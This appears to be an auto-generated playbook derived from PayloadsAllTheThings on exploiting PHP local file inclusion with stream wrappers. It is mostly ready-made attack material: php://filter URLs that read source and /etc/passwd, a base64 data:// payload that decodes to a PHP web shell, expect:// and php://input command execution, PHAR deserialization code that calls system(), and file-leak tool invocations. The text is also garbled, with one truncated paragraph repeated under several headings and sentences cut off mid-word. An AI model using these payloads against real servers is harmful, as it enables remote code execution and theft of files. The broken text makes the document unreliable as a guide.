# Inclusion Using Wrappers

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EEDB0F5CA2534666`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: File Inclusion/Wrappers.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/File%20Inclusion/Wrappers.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Wrapper php://filter Wrapper data:// Wrapper expect:// Wrapper input:// Wrapper zip:// Wrapper phar:// PHAR Archive Structure PHAR Deserialization Wrapper convert.iconv:// and dechunk:// Leak file content from error-based oracle Leak file content inside a custom format output References

## Concept

Wrapper php://filter Wrapper data:// Wrapper expect:// Wrapper input:// Wrapper zip:// Wrapper phar:// PHAR Archive Structure PHAR Deserialization Wrapper convert.iconv:// and dechunk:// Leak file content from error-based oracle Leak file content inside a custom format output References

## Objective

Reproduce the documented solution for Inclusion Using Wrappers and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Wrapper php://filter
- Wrapper php://filter (command 2)
- Wrapper php://filter (command 3)
- Wrapper data://

## Tools

curl, python, file

## Phases

### analysis: Wrapper php://filter

The part "php://filter" is case insensitive Wrappers can be chained with a compression wrapper for large files. NOTE: Wrappers can be chained multiple times using | or /: Multiple base64 decodes: php://filter/convert.base64-decoder|convert.base64-decode|convert.base64-decode/resource=%s deflate then base64encode (useful for limited character exfil): php://filter/zlib.deflate/convert.base64-encode/resource=/var/www/html/index.php Also there is a way to turn the php://filter into a full RCE. synac

```bash
http://example.com/index.php?page=php://filter/read=string.rot13/resource=index.php
http://example.com/index.php?page=php://filter/convert.iconv.utf-8.utf-16/resource=index.php
http://example.com/index.php?page=php://filter/convert.base64-encode/resource=index.php
http://example.com/index.php?page=pHp://FilTer/convert.base64-encode/resource=index.php
```

### analysis: Wrapper php://filter (command 2)

The part "php://filter" is case insensitive Wrappers can be chained with a compression wrapper for large files. NOTE: Wrappers can be chained multiple times using | or /: Multiple base64 decodes: php://filter/convert.base64-decoder|convert.base64-decode|convert.base64-decode/resource=%s deflate then base64encode (useful for limited character exfil): php://filter/zlib.deflate/convert.base64-encode/resource=/var/www/html/index.php Also there is a way to turn the php://filter into a full RCE. synac

```bash
http://example.com/index.php?page=php://filter/zlib.deflate/convert.base64-encode/resource=/etc/passwd
```

### analysis: Wrapper php://filter (command 3)

The part "php://filter" is case insensitive Wrappers can be chained with a compression wrapper for large files. NOTE: Wrappers can be chained multiple times using | or /: Multiple base64 decodes: php://filter/convert.base64-decoder|convert.base64-decode|convert.base64-decode/resource=%s deflate then base64encode (useful for limited character exfil): php://filter/zlib.deflate/convert.base64-encode/resource=/var/www/html/index.php Also there is a way to turn the php://filter into a full RCE. synac

```bash
./kadimus -u "http://example.com/index.php?page=vuln" -S -f "index.php%00" -O index.php --parameter page
curl "http://example.com/index.php?page=php://filter/convert.base64-encode/resource=index.php" | base64 -d > index.php
```

### analysis: Wrapper data://

The payload encoded in base64 is "". Fun fact: you can trigger an XSS and bypass the Chrome Auditor with : http://example.com/index.php?page=data:application/x-httpd-php;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+

```bash
http://example.net/?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ZWNobyAnU2hlbGwgZG9uZSAhJzsgPz4=
```

### analysis: Wrapper expect://

When used in PHP or a similar application, it may allow an attacker to specify commands to execute in the system's shell, as the expect:// wrapper can invoke shell commands as part of its input.

```bash
http://example.com/index.php?page=expect://id
http://example.com/index.php?page=expect://ls
```

### analysis: Wrapper input://

Specify your payload in the POST parameters, this can be done with a simple curl command. Alternatively, Kadimus has a module to automate this attack.

```bash
curl -X POST --data "" "https://example.com/index.php?page=php://input%00" -k -v
```

### analysis: Wrapper input:// (command 2)

Specify your payload in the POST parameters, this can be done with a simple curl command. Alternatively, Kadimus has a module to automate this attack.

```bash
./kadimus -u "https://example.com/index.php?page=php://input%00"  -C '' -T input
```

### analysis: PHAR deserialization

:warning: This technique doesn't work on PHP 8+, the deserialization has been removed. If a file operation is now performed on our existing phar file via the phar:// wrapper, then its serialized meta data is unserialized. This vulnerability occurs in the following functions, including file_exists: include, file_get_contents, file_put_contents, copy, file_exists, is_executable, is_file, is_dir, is_link, is_writable, fileperms, fileinode, filesize, fileowner, filegroup, fileatime, filemtime, filec

```php
class AnyClass {
    public $data = null;
    public function __construct($data) {
        $this->data = $data;
    }
    
    function __destruct() {
        system($this->data);
    }
}

...
echo file_exists($_GET['page']);
```

### analysis: PHAR deserialization (command 2)

:warning: This technique doesn't work on PHP 8+, the deserialization has been removed. If a file operation is now performed on our existing phar file via the phar:// wrapper, then its serialized meta data is unserialized. This vulnerability occurs in the following functions, including file_exists: include, file_get_contents, file_put_contents, copy, file_exists, is_executable, is_file, is_dir, is_link, is_writable, fileperms, fileinode, filesize, fileowner, filegroup, fileatime, filemtime, filec

```php
// create new Phar
$phar = new Phar('deser.phar');
$phar->startBuffering();
$phar->addFromString('test.txt', 'text');
$phar->setStub('');

// add object of any class as meta data
class AnyClass {
    public $data = null;
    public function __construct($data) {
        $this->data = $data;
    }
    
    function __destruct() {
        system($this->data);
    }
}
$object = new AnyClass('whoami');
$phar->setMetadata($object);
$phar->stopBuffering();
```

### analysis: PHAR deserialization (command 3)

:warning: This technique doesn't work on PHP 8+, the deserialization has been removed. If a file operation is now performed on our existing phar file via the phar:// wrapper, then its serialized meta data is unserialized. This vulnerability occurs in the following functions, including file_exists: include, file_get_contents, file_put_contents, copy, file_exists, is_executable, is_file, is_dir, is_link, is_writable, fileperms, fileinode, filesize, fileowner, filegroup, fileatime, filemtime, filec

```php
$phar->setStub("\xff\xd8\xff\n");
```

### analysis: Leak file content from error-based oracle

convert.iconv://: convert input into another folder (convert.iconv.utf-16le.utf-8) dechunk://: if the string contains no newlines, it will wipe the entire string if and only if the string starts with A-Fa-f0-9 The goal of this exploitation is to leak the content of a file, one character at a time, based on the DownUnderCTF writeup. Requirements: Backend must not use file_exists or is_file. Vulnerable parameter should be in a POST request. You can't leak more than 135 characters in a GET request

```bash
python3 filters_chain_oracle_exploit.py --target http://127.0.0.1 --file '/test' --parameter 0
[*] The following URL is targeted : http://127.0.0.1
[*] The following local file is leaked : /test
[*] Running POST requests
[+] File /test leak is finished!
```

### analysis: Leak file content inside a custom format output

ambionics/wrapwrap - Generates a php://filter chain that adds a prefix and a suffix to the contents of a file. To obtain the contents of some file, we would like to have: {"message":""}. This can be used against vulnerable code like the following.

```bash
./wrapwrap.py /etc/passwd 'PREFIX' 'SUFFIX' 1000
./wrapwrap.py /etc/passwd '{"message":"' '"}' 1000
./wrapwrap.py /etc/passwd '' '' 1000
```

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `File Inclusion/Wrappers.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/File%20Inclusion/Wrappers.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
